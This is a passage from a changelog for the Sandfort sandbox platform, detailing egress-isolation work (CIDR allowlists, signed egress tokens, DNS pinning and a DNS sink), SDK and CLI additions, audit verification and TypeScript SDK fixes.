  latest beat itself reported readiness — a stale flag left by a rollback to older worker
  code fails closed, and with no qualifying node the create answers 409 "no node can run
  egress-allowlisted sandboxes" with no local fallback. The owning node mints the `sfe2_`
  token (`services/egress_provision.py`) in its own unit of work strictly before
  `driver.create`; a node without egress settings records the new error code
  `egress_unavailable` and never creates a container; a retried job finds the stored env
  and does not mint again. A sandbox needs the egress stack exactly when its allowlist is
  not null and the network does not block all hosts, so a create with `[]` (block_all)
  needs no egress node, while a PATCH to `[]` before the job runs still mints, and the
  credential serves a later re-widen. `Lifecycle.spec` builds egress labels for both the
  inline and job paths and the `MountingLifecycle` egress merge is gone. Volume refusal
  (422) and the reset refusal stay in jobs mode, so a jobs-mode token is never refreshed —
  an allowlisted jobs sandbox that outlives its token TTL loses egress
  (`docs/operations.md`). The SDK `ErrorCode` literal gains `egress_unavailable`.
  (`src/sandfort/migrations/versions/r0028_node_egress_ready.py`,
  `src/sandfort/services/egress_provision.py`, `node_registry.py`, `sandbox_jobs.py`,
  `sandboxes.py`, `src/sandfort/domain/node.py`, `sandbox.py`, `db/models/nodes.py`,
  `db/repositories/nodes.py`, `api/wiring.py`, `api/schemas/sandboxes.py`,
  `sdk/python/src/sandfort_sdk/error_codes.py`, `openapi/sandfort.v1.json`,
  `docs/operations.md`, `tests/test_egress_jobs_v2.py`, `test_placement_egress_v2.py`;
  this commit)

#### Round 87 (after tag v0.1.0-beta.81; egress v2 round 4: controlled DNS)
- **feat(egress): DNS pinning, DNS sink for the container tier, driver dns config and host
  rules (2026-11-24).** The proxy pins a name's vetted address set per (sandbox, name) for
  `SANDFORT_EGRESS_DNS_PIN_S` seconds (default 30, 0 restores one resolution per CONNECT):
  inside the window CONNECTs reuse the pinned set, a set is pinned only after a connection
  succeeded, a pin is dropped when the policy no longer admits the name (also for sandboxes
  with no open tunnel), and when every pinned address fails the pin is dropped and the name
  re-resolved once within the existing budgets. Caps: 256 pins per sandbox, 65536 total,
  LRU. The proxy serves a DNS sink (`SANDFORT_EGRESS_DNS_SINK_LISTEN`, udp and tcp 53):
  every query is answered REFUSED, nothing is forwarded, per-source counts are logged once
  a minute and queried names are never logged; binding port 53 needs `CAP_NET_BIND_SERVICE`
  or root. With `SANDFORT_EGRESS_DNS_SINK_ADDRESS` set on the api, `container`-tier
  sandboxes on `sf-egress-net` get `dns=[sink]` — fail closed: every runtime except the
  runsc and kata families counts as the container tier; unset keeps v1 behavior with one
  startup warning, and sandboxes created before the sink keep their old resolvers until
  reset. `ensure_network` refuses an `sf-egress-net` with `EnableIPv6`, at adoption and now
  also right after create; `host-setup.sh` creates it with `--ipv6=false` and sources
  `deploy/egress-dns-sink.sh`, which opens udp and tcp 53 to the sink address only. The
  prod probe gains a DNS canary (resolving a public name is a finding). Denied CONNECT
  names are logged as length plus keyed digest, never raw. `examples/gate11.py` checks P1,
  D1 and D3 end to end; D3/D4 (`tests/test_docker_egress_dns_v2.py`, docker-marked) and
  gate 11 run on the Linux beta VM, and until they pass the `container`-tier DNS side
  channel wording in `docs/isolation-tiers.md` stays. (`src/sandfort/egress/pinning.py`,
  `dns_sink.py`, `upstream.py`, `proxy.py`, `slots.py`, `logname.py`, `proxy_limits.py`,
  `src/sandfort/config.py`, `src/sandfort/drivers/docker/hardening.py`, `networks.py`,
  `egress_probe_dns.py`, `egress_probe.py`, `deploy/egress-dns-sink.sh`, `host-setup.sh`,
  `release-bundle.sh`, `examples/gate11.py`, `docs/operations.md`, ten new test files;
  this commit)

#### Round 86b (after tag v0.1.0-beta.81; egress v2 round 3: SDK and CLI clients)
- **feat(sdk,cli): set_egress_allowlist and sandbox egress set/show (2026-11-24).** The
  Python SDK gains `set_egress_allowlist(sandbox_id, entries)` on `Client` and
  `AsyncClient`: one PATCH to `/v1/sandboxes/{id}`, entries sent as given and validated by
  the server, `[]` blocks every connection, and a bare string or `None` raises `TypeError`
  before any request. `SandboxInfo` carries `egress_policy_generation` (0 when an older
  server omits the field or sends null; any other wrong type raises `InvalidResponseError`)
  and `egress_allowlist`; unknown response fields are ignored (case K4). The 409 refusals
  (no allowlist, blocked create, legacy credential) surface as `InvalidState`, matching the
  server's `INVALID_STATE` code. The CLI gains `sandfort sandbox egress set <id>
  (--allow ENTRY ... | --deny-all)` and `sandfort sandbox egress show <id>`, honoring the
  global `--json`; exactly one of `--allow` and `--deny-all` is required. The TypeScript
  SDK's `updateSandbox({egressAllowlist})` stays a separate follow-up.
  (`sdk/python/src/sandfort_sdk/egress.py`, `client.py`, `async_client.py`, `models.py`,
  `cli/src/sandfort_cli/egress_cmd.py`, `main.py`, `tests/test_sdk_egress_r86b.py`,
  `tests/test_cli_egress_r86b.py`; this commit)

#### Round 86a (after tag v0.1.0-beta.81; egress v2 round 3: server side of the policy channel)
- **feat(egress): r0027 migration, internal policy route, PATCH egress_allowlist and v2
  token minting (2026-11-24).** The api now answers `POST /internal/egress/v1/policies` (out
  of the public spec), mounted only when `SANDFORT_EGRESS_POLICY_ROUTE_ENABLED` is set and
  the egress secret is configured; a deployment whose proxy sets the policy URL must enable
  it on the api instances that URL points at. Requests follow the HMAC scheme of round 2
  with two review amendments: the client draws a fresh nonce into each request body, and the
  response MAC covers the request body hash, so a captured 200 answers no later request even
  for the same ids inside the 30 second window; the body's `issued_at` is checked against
  the signature timestamp, and a stale or malformed auth header is refused before the body
  is read. Sandboxes carry a policy generation and a credential epoch (migration r0027,
  defaults 0, no backfill). PATCH can replace a non-empty allowlist (generation + 1,
  `sandbox.egress_updated` audit row in the same transaction), set it to `[]` to refuse
  every connection, and never remove it. Create mints `sfe2_` v2 tokens with generation 1
  and reset raises the credential epoch, so the previous container's token is revoked
  through the proxy's lookup, also for a sandbox whose allowlist was PATCHed to `[]`; a
  driver failure while the reset removes the old container records the sandbox as a failed
  reset instead of leaving a started container with a revoked token unreported. Legacy
  sandboxes answer 409 with a reset hint. The SDK and CLI
  client surface follows in its own round. (`src/sandfort/migrations/versions/r0027_egress_v2.py`,
  `src/sandfort/db/models/sandboxes.py`, `db/repositories/sandboxes.py`,
  `src/sandfort/domain/sandbox.py`, `src/sandfort/egress/env.py`, `policy_wire.py`,
  `policy_client.py`, `src/sandfort/services/egress_update.py`, `egress_policy.py`,
  `sandboxes.py`, `sandbox_reset.py`, `src/sandfort/api/routes/egress_policy.py`,
  `api/app.py`, `api/routes/sandboxes.py`, `api/schemas/sandboxes.py`, `config.py`,
  `openapi/sandfort.v1.json`, `tests/test_egress_migration_v2.py`,
  `test_egress_patch_v2.py`, `test_egress_policy_route_v2.py`, `test_egress_mint_v2.py`;
  this commit)

#### Round 85 (after tag v0.1.0-beta.81; egress v2 round 2: proxy side of the policy channel)
- **feat(egress): signed sfe2_ tokens, policy lookup client and admission re-check in the
  proxy (2026-11-24).** The proxy can now fetch per-sandbox egress policies from an internal
  api route over HMAC-signed requests and responses (keys derived from
  `SANDFORT_EGRESS_SECRET`, 30 second freshness window, any unverified response is treated
  as unavailable and fails closed with 503). `sfe2_` v2 tokens carry only the sandbox id and
  a credential epoch and are verified under a derived key. With
  `SANDFORT_EGRESS_POLICY_URL` set, v1 tokens are looked up too and decided by the stored
  row, never the claims, so delete and reset revoke them. A cached policy lives
  `SANDFORT_EGRESS_POLICY_CACHE_S` seconds, open tunnels are re-checked by a sweep and on
  every policy change and closed after `SANDFORT_EGRESS_POLICY_MAX_STALE_S` when lookups
  fail. The single 15 second admission deadline is replaced by per-phase budgets (request
  read 15 s, lookup 2 s, resolve 5 s, connect 10 s per address and 12 s per round, 38 s in
  all), so a slow upstream can hold its slots for up to 38 s without raising any cap.
  Nothing mints v2 tokens yet and deployments leave the policy URL unset until round 3, so
  deployed behavior does not change. (`src/sandfort/egress/policy_wire.py`, `tokens_v2.py`,
  `auth.py`, `policy_client.py`, `admission.py`, `tunnels.py`, `upstream.py`, `proxy.py`,
  `proxy_limits.py`, `tests/test_egress_tokens_v2.py`, `test_egress_policy_wire_v2.py`,
  `test_egress_policy_client_v2.py`, `test_egress_tunnels_v2.py`, `test_egress_proxy_v2.py`,
  `test_egress_admission_v2.py`, `test_egress_legacy_lookup_v2.py`; this commit)

#### Round 84 (after tag v0.1.0-beta.81; egress v2 round 1: CIDR address rules)
- **feat(egress): CIDR allowlist entries and IP-literal CONNECT targets (2026-11-24).**
  An `egress_allowlist` entry may now be a canonical CIDR range next to host names and
  leading-dot domains. A range needs a prefix of at least /8 (IPv4) or /32 (IPv6), must be
  entirely global (no loopback, link-local, private, shared, multicast, reserved or
  documentation addresses), must not overlap the server's denied networks
  (`SANDFORT_EGRESS_DENIED_CIDRS`), must name the network address and must already be written
  in canonical form; anything else is a 422 that names the entry. The entry cap counts all
  three forms. The proxy admits an IP-literal target only through a CIDR rule and never
  through a name rule, and a name that matches no host or domain rule is refused before any
  resolution, so a CIDR rule never admits a name. An IPv4-mapped IPv6 literal folds to IPv4
  before rule match and vetting, a zone id in the target is a 400 (also for a `%` in a plain
  name target, which before was a 403), and the always-refused prefix set covers NAT64, 6to4
  and Teredo plus, after review, the IPv4-compatible block `::/96` (except `::` and `::1`),
  the IPv4-translated SIIT block `::ffff:0:0:0/96` and deprecated site-local `fec0::/10`;
  validation likewise refuses those ranges, `5f00::/16` (SRv6 SIDs) and a zone id inside a
  CIDR entry. The node's denied list still wins over a
  tenant rule, and the port check still runs before rule match. Tokens are unchanged: CIDR
  entries travel in the existing `allow` claim. Resolve, vet and connect moved from
  `proxy.py` to `upstream.py`, and the rule matcher lives in `rules.py`.
  (`src/sandfort/domain/egress_entries.py`, `src/sandfort/domain/sandbox.py`,
  `src/sandfort/egress/rules.py`, `src/sandfort/egress/upstream.py`,
  `src/sandfort/egress/proxy.py`, `src/sandfort/egress/proxy_limits.py`,
  `src/sandfort/services/sandboxes.py`, `src/sandfort/api/schemas/sandboxes.py`,
  `openapi/sandfort.v1.json`, `tests/test_egress_rules_v2.py`,
  `tests/test_egress_cidr_proxy_v2.py`, `tests/test_egress_cidr_validation_v2.py`; this commit)

#### Round 79 (after tag v0.1.0-beta.81; the Kubernetes kit names the published image)
- **chore(ts-sdk): `@sandfort/sdk` 0.2.1 published to the public npm registry (2026-11-24).**
  First public npm release; before this the TypeScript SDK shipped only as signed tarballs.
  `package.json` gains `publishConfig.access: public`, `homepage` and `keywords`; the tarball
  carries `dist`, `README.md` and `LICENSE` only (113 files, 124.0 kB packed, shasum
  `54a85475b07c2edc85fe8cd70b298ecd3d33f943`). Published from this commit's tree with all 807
  SDK tests passing; no code change. (`sdk/typescript/package.json`; this commit)
- **feat(sdk,cli): org binding for the verification of the signed audit trailer (2026-11-24,
  additive).** Before, a genuinely signed export of org B verified as ok when it was presented as
  the export of org A, because the result did not say which org the head names. In the Python
  SDK `HeadVerification` and `ExportVerification` now carry `org_id`, the head's `org_id` when it
  is a non-empty text (else `None`), on every outcome. `verify_head`, `verify_export`,
  `export_result` and the `Audit` / `AsyncAudit` facade methods take a keyword-only
  `expected_org_id`: a signed head that names another org, or none, fails with the new reason
  `expected_org_mismatch`, checked after the signature and before `signed_at`, so an unsigned or
  tampered head keeps its own reason. An empty `expected_org_id` raises `ValueError`. The row
  level reason `org_mismatch` (a row's org differs from the head's) is unchanged. In the CLI,
  `sandfort audit verify-head` gains `--expect-org <org_id>` (an empty value is a usage error,
  exit 2) and its json document gains `org_id`; a mismatch exits 3. Without `expected_org_id` and
  `--expect-org` the checks are the same as before. The TypeScript SDK 0.2.1 (additive) has the
  same semantics: `HeadVerification` and `ExportVerification` carry `orgId` (`string | null`),
  `verifyHead(headLine, publicKey, { expectedOrgId })` and `verifyExport(lines, publicKey,
  { expectedOrgId })` (also `client.audit.verifyHead` and `client.audit.verifyExport`) fail with
  `expected_org_mismatch` at the same place, an empty `expectedOrgId` throws `ValidationError`,
  and the new type `VerifyHeadOptions` is exported. (`sdk/python/src/sandfort_sdk/audit_head.py`,
  `audit_export.py`, `audit_verify.py`, `cli/src/sandfort_cli/audit_verify_cmd.py`,
  `tests/test_sdk_audit_org_r82.py`, `tests/test_cli_audit_org_r82.py`,
  `sdk/typescript/src/audit-head.ts`, `audit-export-verify.ts`, `audit.ts`,
  `sdk/typescript/tests/audit-head.test.ts`; this commit)
- **feat(mcp): package the MCP server as sandfort-mcp (PyPI) with server.json for the MCP
  registry.** `mcp_server/pyproject.toml` builds the single module `sandfort_mcp` with the
  console script `sandfort-mcp`, and `mcp_server/README.md` is the long description. `server.json`
  in the repo root describes the stdio package for the registry. No tool or behaviour changed.
  (`mcp_server/pyproject.toml`, `server.json`, `tests/test_mcp_package_r78.py`; this commit;
  the hash is recorded in the next round)
- **feat(ts-sdk): signed audit trailer verification and nullable `imageRef` (0.2.0, BREAKING).**
  TypeScript SDK 0.2.0 changes `SnapshotInfo.imageRef` from `string` to `string | null`: the
  server answers `image_ref: null` to label-scoped API keys (`openapi/sandfort.v1.json`,
  `SnapshotResponse.image_ref`), and 0.1.x rejected that answer with `InvalidResponseError`, so
  every snapshot call failed for such a key. Code that reads `imageRef` as a string must handle
  `null`. It also adds verification of the signed `audit_head` trailer of an audit export, at
  parity with the Python SDK and with no new runtime dependency (`node:crypto`):
  `verifyHead(headLine, publicKey)` (Ed25519 over the head without `signature` and `hmac`,
  compact sorted-key ASCII JSON; the key in the line is only compared with the trust anchor;
  reasons `unsigned`, `signature`, `key_mismatch`, `undated`, `future_signed_at`) and
  `verifyExport(lines, publicKey, { allowUnchained?, previous? })` (content binding with row
  count, first row id and SHA-256, last row against the head, `prev_hash` linkage, rows without
  a hash, byte-prefix continuation). `client.audit.verifyHead`, `client.audit.verifyExport` and
  `client.audit.publicKey()` accept `"status"` as the key to read `audit_public_key` from
  `GET /v1/status`, and `client.status()` now returns `auditPublicKey` and
  `auditKeyFingerprint`. As in the Python SDK, the keyed row hashes and the head `hmac` are not
  recomputed, so only `client.audit.verifyChain()` proves the whole chain. Internally
  `src/client.ts` was split into `client-base.ts`, `client-options.ts`, `client-create.ts` and
  `client-waits.ts` (every source file is under 400 lines); no export changed. The stale
  `package-lock.json` version (0.1.7) was regenerated. The TypeScript SDK still has no members,
  SSO or SCIM client. (`sdk/typescript/src/audit-head.ts`, `sdk/typescript/src/audit-export-verify.ts`,
  `sdk/typescript/src/audit-scan.ts`, `sdk/typescript/src/snapshots.ts`,
  `sdk/typescript/tests/audit-head.test.ts`, `sdk/typescript/tests/audit-export-verify.test.ts`,
  `sdk/typescript/tests/snapshot-image-ref.test.ts`; this commit; the hash is recorded in the
  next round)
- **feat(ts-sdk): image builder (0.1.10).** TypeScript SDK 0.1.10 adds the declarative image
  builder of the Python SDK: an immutable `Image` DSL (`Image.debianSlim()`, `Image.fromImage`,
  `pipInstall`, `aptInstall`, `env`, `workdir`, `addFile`, `serialize()`; the spec JSON is
  checked against output of the Python DSL for the same inputs), `client.buildSnapshot(image,
  { name? })` (`POST /v1/images/builds`; a raw wire-form spec is also accepted) and
  `client.followBuildLogs(snapshotId)` (`GET /v1/images/builds/{snapshot_id}/logs`, yielding
  `log` events and the final `state` event). The TypeScript SDK still has no members, SSO or
  SCIM client and does not verify the signed audit trailer. (`sdk/typescript/src/image.ts`,
  `sdk/typescript/src/image-builds.ts`, `sdk/typescript/tests/image-spec.test.ts`,
  `sdk/typescript/tests/image-builds.test.ts`; this commit; the hash is recorded in the next
  round)
- **feat(ts-sdk): interactive PTY.** TypeScript SDK 0.1.9 adds the PTY client: `createPty`,
  `connectPty`, `listPtys`, `getPty`, `resizePty`, `deletePty` and a `PtySession`
  (async-iterate output bytes, `send`, REST `resize`, `exitCode` from the 4000+n close
  code; 4401 close raises `Unauthorized`). `connectPty` dials with the global `WebSocket`
  (Node 22+ or a browser) or a `webSocket` factory passed as a client option; the package
  keeps zero runtime dependencies. (`sdk/typescript/src/pty.ts`; this commit; the hash is
  recorded in the next round)
- **feat(sdk,cli,ts): `inherit_resources` reaches all three clients; snapshots expose their
  recorded resources.** The Python SDK gains keyword-only `inherit_resources: bool = False` on
  `create_sandbox` (sync and async; the key is sent only when True) and `SnapshotInfo.resources`
  (`Resources | None`) (05a51578). The CLI gains `sandbox create --inherit-resources`, and
  `sandfort snapshot` detail output prints `cpu_millicores`/`memory_mib`/`disk_gib` rows when
  recorded (2316fb37). The TypeScript SDK 0.1.8 gains `inheritResources` on `createSandbox`
  and `SnapshotInfo.resources` (`Resources | null`); the OpenAPI conformance test now covers
  the field (`sdk/typescript/src/create-body.ts`, `sdk/typescript/src/snapshots.ts`; this
  commit; the hash is recorded in the next round). Closes the "SDK/CLI/TypeScript parameters
  are follow-ups" note of the snapshot-resources entry below.
- **feat(preflight): a prod tier map with a blank runtime is refused unless explicitly
  acknowledged.** An explicit `SANDFORT_ISOLATION_RUNTIMES` entry like `container=` means the
  tier runs on whatever the daemon default runtime is; prod preflight now refuses that start
  and names the blank tiers, unless `SANDFORT_ALLOW_DEFAULT_RUNTIME_TIER=true` accepts it.
  The gvisor/microvm family check is also repeated in preflight for settings built in code.
  Legacy single-runtime mode (no tier map) is unchanged. New `tier runtimes` admin doctor row
  mirrors the gate; `deploy/node-setup.sh` and the runbook example now recommend
  `container=runc`. (`src/sandfort/preflight.py`, `src/sandfort/config.py`,
  `src/sandfort/admin_doctor_rows.py`, `src/sandfort/admin_doctor.py`; this commit; the hash
  is recorded in the next round)
- **feat(api): snapshots record the source sandbox's resources; creates can adopt them with
  `inherit_resources`.** A snapshot taken from a sandbox now stores the source's
  `cpu_millicores`, `memory_mib` and `disk_gib` (migration 0026; `SnapshotResponse` exposes
  them, null for registered or built images and for older rows). `POST /v1/sandboxes` gains an
  opt-in `inherit_resources: bool` flag: from a snapshot with recorded values, each resource
  field the request did not set explicitly is taken from the record (explicit fields win); the
  per-sandbox maximum is re-checked after the merge (422, no clamping), and a snapshot without
  recorded resources makes the flag a no-op. Default behavior is unchanged. SDK/CLI/TypeScript
  parameters are follow-ups. (`src/sandfort/services/snapshot_resources.py`,
  `src/sandfort/migrations/versions/r0026_snapshot_resources.py`; this commit; the hash is
  recorded in the next round)
- **feat(api): the per-org live-log-stream cap now covers command-log follow and build-log
  SSE.** The two remaining follow endpoints (`GET .../commands/{id}/logs/follow` and `GET
  /v1/snapshots/{id}/logs`) take a slot from the same `SANDFORT_MAX_LOG_STREAMS_PER_ORG` pool
  as container-log follow, so one cap bounds all live log streams of an org; the slot is held
  before the command or build lookup, over the cap the answer is 503 `CAPACITY` with
  `Retry-After: 30`, and the slot frees when the stream closes, including never-read bodies.
  (`src/sandfort/api/held_stream.py` `capped_body`,
  `src/sandfort/api/routes/toolbox/sessions.py`, `src/sandfort/api/routes/image_builds.py`;
  this commit; the hash is recorded in the next round)
- **feat(mcp): filesystem tools for the stdio MCP server.** Six new tools next to the
  existing eight: `list_directory` (at most 1000 entries, `truncated` flag), `stat_path`,
  `make_directory`, `delete_path` (`recursive` off by default), `upload_binary_file` and
  `download_binary_file` (base64; the 1 MiB limit of the text tools applies, checked before
  decoding on upload; base64 inflates the payload by about a third). Same error convention as
  the existing tools (`error: <message>`). (`mcp_server/sandfort_mcp.py`; this commit; the
  hash is recorded in the next round)
- **feat(api): per-org cap on live container-log follow streams.** `GET
  /v1/sandboxes/{id}/logs?follow=true` now takes a per-org slot
  (`SANDFORT_MAX_LOG_STREAMS_PER_ORG`, default 16, per process, `0` = no cap); over the cap
  the answer is 503 `CAPACITY` with `Retry-After: 30` and no audit row is written for the
  refused follow. The slot frees when the stream closes, including bodies the client never
  reads (`weakref.finalize` on the wrapped generator). Non-follow log reads take no slot;
  command-log follow and build-log SSE stay uncapped and remain on the roadmap. Terminals and
  async commands were already capped. (`src/sandfort/api/routes/sandbox_logs.py`,
  `src/sandfort/api/held_stream.py`, `src/sandfort/config.py`, `src/sandfort/api/wiring.py`;
  this commit; the hash is recorded in the next round)
- **feat(ops): optional bearer token for `GET /metrics`.** With `SANDFORT_METRICS_TOKEN` set
  (at least 32 printable ASCII characters), the endpoint requires `Authorization: Bearer
  <token>` — compared in constant time — and answers 401 with one fixed message on any
  failure, before touching the database; unset, `/metrics` stays open as before. The token is
  kept out of `repr(Settings)` and out of error texts, and the route stays outside the OpenAPI
  spec. Keep the endpoint cluster-internal either way: the token travels in clear text without
  TLS in front. (`src/sandfort/api/metrics_auth.py`, `src/sandfort/config.py`,
  `src/sandfort/api/app.py`; this commit; the hash is recorded in the next round)
- **feat(toolbox): post-exec death probe settles a sandbox killed right after an exit-0
  exec.** A background fork bomb lets an exec answer exit 0 and kills the container a moment
  later; the row kept saying `started` until the next exec or the periodic reconciler pass. On
  the `gvisor` and `microvm` tiers the exec route now schedules one best-effort probe task per
  sandbox that re-inspects the container 2, 6 and 15 seconds after the latest exec and settles
  a dead one through `Reconciler.mark_stopped_unexpectedly` (state `stopped`, stop cause
  `container_exited`, `sandbox.drift_detected` audit row, existing lifecycle event). A new exec
  extends the pending probe instead of adding a task; the probe never raises into the exec
  path and the reconciler pass stays the safety net. The exec response itself still reports
  exit 0 — the probe settles the row, it does not rewrite the answer.
  (`src/sandfort/api/death_probe.py`, `src/sandfort/api/routes/toolbox/process.py`; this
  commit; the hash is recorded in the next round)
- **feat(sdk,cli): sandbox resize in the Python SDK and the CLI.** `Sandbox.resize` and
  `AsyncSandbox.resize` (keyword-only `cpu_millicores`, `memory_mib`, `disk_gib`; at least one
  required, client-side bounds match the server schema) call `POST /v1/sandboxes/{id}/resize`
  and update the handle, mirroring `reset`; `sandfort sandbox resize <sandbox>
  --cpu-millicores/--memory-mib/--disk-gib` renders the updated sandbox and honours the global
  `--json`. Resize still applies to stopped sandboxes only (server rule, 409 otherwise); the
  TypeScript SDK already had it (checked 2026-11-16). (`sdk/python/src/sandfort_sdk/sandbox.py`,
  `sdk/python/src/sandfort_sdk/handles.py`, `cli/src/sandfort_cli/resize_cmd.py`; this commit;
  the hash is recorded in the next round)
- **feat(preflight): a prod start without an audit chain key is refused unless explicitly
  acknowledged.** Without `SANDFORT_AUDIT_CHAIN_KEY` the audit chain is an unkeyed SHA-256 that
  anyone who can write the database can rewrite consistently; until now prod only logged a
  warning. `check_preflight` now refuses that start; setting
  `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true` (new `Settings` field) starts without a key.
  `Settings.from_env` still does not raise for a missing chain key — the gate lives in preflight,
  like the host-capacity gate. The admin doctor's `audit keys` row mirrors the gate: FAIL in prod
  with neither key and no acknowledgement, WARN when acknowledged; dev and test are unchanged.
  The hosted beta already sets a chain key, so it is unaffected. (`src/sandfort/preflight.py`,
  `src/sandfort/config.py`, `src/sandfort/admin_doctor_rows.py`; this commit; the hash is
  recorded in the next round)
- **chore(deploy): the Kubernetes kit and the runbook name the published image
  `ghcr.io/malinele/sandfort:v0.1.0-beta.81` instead of the `registry.example.com/sandfort:TAG`
  placeholder.** The repository and the GHCR package are public since tag `v0.1.0-beta.81`
  (anonymous pull verified 2026-11-23). Building from `deploy/Dockerfile` and pushing to your own
  registry remains supported, and is required for older tags, which have no published image.
  (`deploy/k8s/api.yaml`, `deploy/k8s/kustomization.yaml`, `deploy/k8s/README.md`,
  `docs/operations.md`; 740e20fa)
- **docs(recipes): agent tool loop — wiring a model's tool-use loop to a sandbox through the
  Python SDK.** `docs/recipes/agent-tool-loop.md` shows three tools (`run_command`,
  `write_file`, `read_file`) over `process_exec` and the fs API, driven by the Anthropic SDK
  tool runner; `examples/agent_tool_loop.py` runs the same loop with a scripted stand-in for
  the model, so it needs no model API key and exits non-zero on failure (ran locally against
  real Docker: `AGENT TOOL LOOP: PASS`, 3.9 s). (912053eb)
- **docs(recipes): OpenAI tool loop — the same three tools driven by a hand-written Chat
  Completions tool-calling loop.** `docs/recipes/openai-tool-loop.md` shows the `tools` JSON
  Schema definitions, executing `tool_calls` and appending `role: "tool"` results keyed by
  `tool_call_id`; `examples/openai_tool_loop.py` runs the loop with a scripted stand-in for the
  model, so it needs no `openai` package and no API key and exits non-zero on failure (ran
  locally against real Docker: `OPENAI TOOL LOOP: PASS`, 3.9 s). The OpenAI request and response
  side is not exercised by the example. (this commit; the hash is recorded in the next round)

#### Round 78 (after tag v0.1.0-beta.80; TypeScript SDK 0.1.7: snapshot export download)
- **feat(ts-sdk): snapshot export — download of the `docker save` tar from the TypeScript SDK.**
  `client.exportSnapshotStream(id)` streams the tar chunk by chunk (`GET /v1/snapshots/{id}/export`,
  `Accept: application/x-tar`), `client.exportSnapshotBytes(id)` returns the whole tar in memory;
  the server responds 409 (`InvalidState`) while the snapshot is not `ready`. The per-request timeout of the export
  has a lower bound `SNAPSHOT_EXPORT_MIN_TIMEOUT_MS` (1 h) on the whole stream, body included
  (an explicit `timeoutMs` replaces it; `deadlineMs` does not raise it); an empty `snapshotId` is a
  `ValidationError` before sending; abort (`AbortSignal`), a wrong 2xx content-type and a body without
  a stream are mapped to typed errors following the audit export pattern.
  (`sdk/typescript/src/snapshot-export.ts`, `snapshots.ts`, `client.ts`, `index.ts`; tests
  `tests/snapshot-export.test.ts`, TDD, manual mutants; package version 0.1.7)

#### Round 77 (after tag v0.1.0-beta.80; TypeScript SDK 0.1.6: snapshot registration)
- **feat(ts-sdk): `registerSnapshot` — registering a registry image as a snapshot from the
  TypeScript SDK.** `client.registerSnapshot(image, { name?, labels? })` and
  `client.snapshots.register(...)` send `POST /v1/snapshots` (body `{image, name?, labels?}`,
  same shape as Python `client.snapshots.register`); the server pulls the image and responds `ready`.
  An empty image and invalid labels are rejected before sending (`ValidationError`, same rules as
  volume labels). Snapshot export remains uncovered in the TS SDK (REST). (`sdk/typescript/src/snapshots.ts`,
  `client.ts`, `index.ts`; tests `tests/snapshot-register.test.ts`, TDD, 2 manual mutants
  killed; package version 0.1.6)

#### Round 76 (after tag v0.1.0-beta.79; snapshot export without `/.dockerenv`, design partner finding E-001 of 2026-11-18)
- **fix(export): the export tar filter also drops Docker's `/.dockerenv` marker (finding E-001,
  round E of snapshot export, closed PASS with an accepted LOW finding).** `docker export`
  materializes a zero-byte `/.dockerenv` even for a never-started container (reproduced
  outside the beta host on the pinned `busybox:1.36` digest), so the exported image carried
  a file the source image does not have. The filter `drop_reserve_file` was renamed to
  `drop_platform_members` and drops root-level platform members (`/.sandfort-reserve`
  and `/.dockerenv`); nested `opt/.dockerenv` and similar user files are kept.
  (`src/sandfort/drivers/docker/tar_filter.py`, `image_export.py`; tests
  `tests/test_snapshot_export_reserve.py` — new predicate `is_platform_member`, offline
  check of the exported tar's members and in the `@pytest.mark.docker` test)

#### Round 75 (after tag v0.1.0-beta.79; TypeScript SDK 0.1.2 and OpenAPI 200-reuse, findings of the live TS round 2026-11-17)
- **fix(sdk-ts): `createSnapshot` exposes the REST field `labels` (finding of phase 4 of the TS round).**
  `snapshotFromSandboxBody` and `Snapshots.createFromSandbox` accept optional `labels`
  (same limits and rules as volume labels, `checkLabels` from `volumes.ts`);
  `CreateSnapshotOptions.labels` passes them through, a body without `labels` stays unchanged.
  The new type `CreateFromSandboxOptions` is exported. Derived snapshots through the TS SDK are no
  longer necessarily `labels={}`. (`sdk/typescript/src/{snapshots,client,volumes,index}.ts`;
  tests `sdk/typescript/tests/snapshot-labels.test.ts`, 7 tests; 595 in total)
- **fix(openapi): the create code context operation also declares a 200 reuse response (finding of phase 3b
  of the TS round).** The route returns 200 with `created=false` for the name of a live context (c5495cd), but the
  spec declared only 201. The decorator now declares 200 with the same schema
  (`Envelope[CodeContextResponse]`) and a description of the reuse behavior; spec regenerated.
  (`src/sandfort/api/routes/toolbox/code_contexts.py`, `openapi/sandfort.v1.json`;
  test `tests/test_code_context_reuse_openapi_r75.py`)
- The package version `@sandfort/sdk` was raised to `0.1.2`. Both findings are from the phases of the live TS round
  of Design Partner 1 (2026-11-17, window 09:00–10:30 UTC, all phases PASS after gated
  resumption; close-out in the partner's records). The server was not changed. (7692fe6d)
- **fix(sdk-ts): `SnapshotInfo` keeps `labels` and `isolation` from the response (0.1.3; the partner's
  verification of 0.1.2, item A).** `snapshotFromPayload` built an object without `labels` and
  `isolation`, which the `SnapshotResponse` schema documents (and an empty `labels:{}` was lost; the defect
  also exists in the 0.1.1 decoder). Now: `labels` (default `{}`) and `isolation`
  (default `null`) are in the interface and are copied through the create/get/list/wait paths;
  `optionalLabels` exported from `volumes.ts`. Version `0.1.3`.
  (`sdk/typescript/src/{snapshots,volumes,version}.ts`; tests in
  `tests/snapshot-labels.test.ts`, 599 in total; this commit; the hash is recorded in the next round)
- **fix(sdk-ts): stream timeout classification on Node 20.x (0.1.4; partner's finding, item C).**
  On Node 20.3.0 / Undici 5.22.1, an abort of the stream body read by the SDK's timeout or
  deadline controller arrives as a `DOMException` named `AbortError`, so `followCommandLogs`,
  `streamCodeContextRun` and `audit.exportLines` returned `TransportError` instead of
  `RequestTimeoutError` (11 cases in the partner's suite; on Node 26 the error carries the name
  `TimeoutError` and was classified correctly). `streamReadFailure` now classifies
  `AbortError` without a caller abort as a timeout — the caller's signal is still checked
  first, so cancellation by the caller remains `RequestAbortedError`. Version `0.1.4`.
  (`sdk/typescript/src/stream-failure.ts`; tests `tests/stream-failure.test.ts`, 605 in total;
  this commit; the hash is recorded in the next round)
- **fix(sdk-ts): deadline identity in stream timeout messages on Node 20.x (0.1.5; partner's
  residual C finding).** The fix from 0.1.4 returned the correct class, but the generic message
  "timed out" even when the abort was caused by `deadlineMs` (4 cases with `assert.match(/deadline/)`):
  on Node 20.x / Undici 5 the rejection does not carry the abort reason. The transport now remembers the composite
  signal per Response (`rememberStreamSignal`, WeakMap), and `streamReadFailure` reads the
  `DeadlineExceeded` reason from it and names the deadline ("exceeded its deadline of N ms") in the
  `AbortError` branch too; the per-call timeout stays "timed out", caller cancellation
  stays `RequestAbortedError`. Version `0.1.5`.
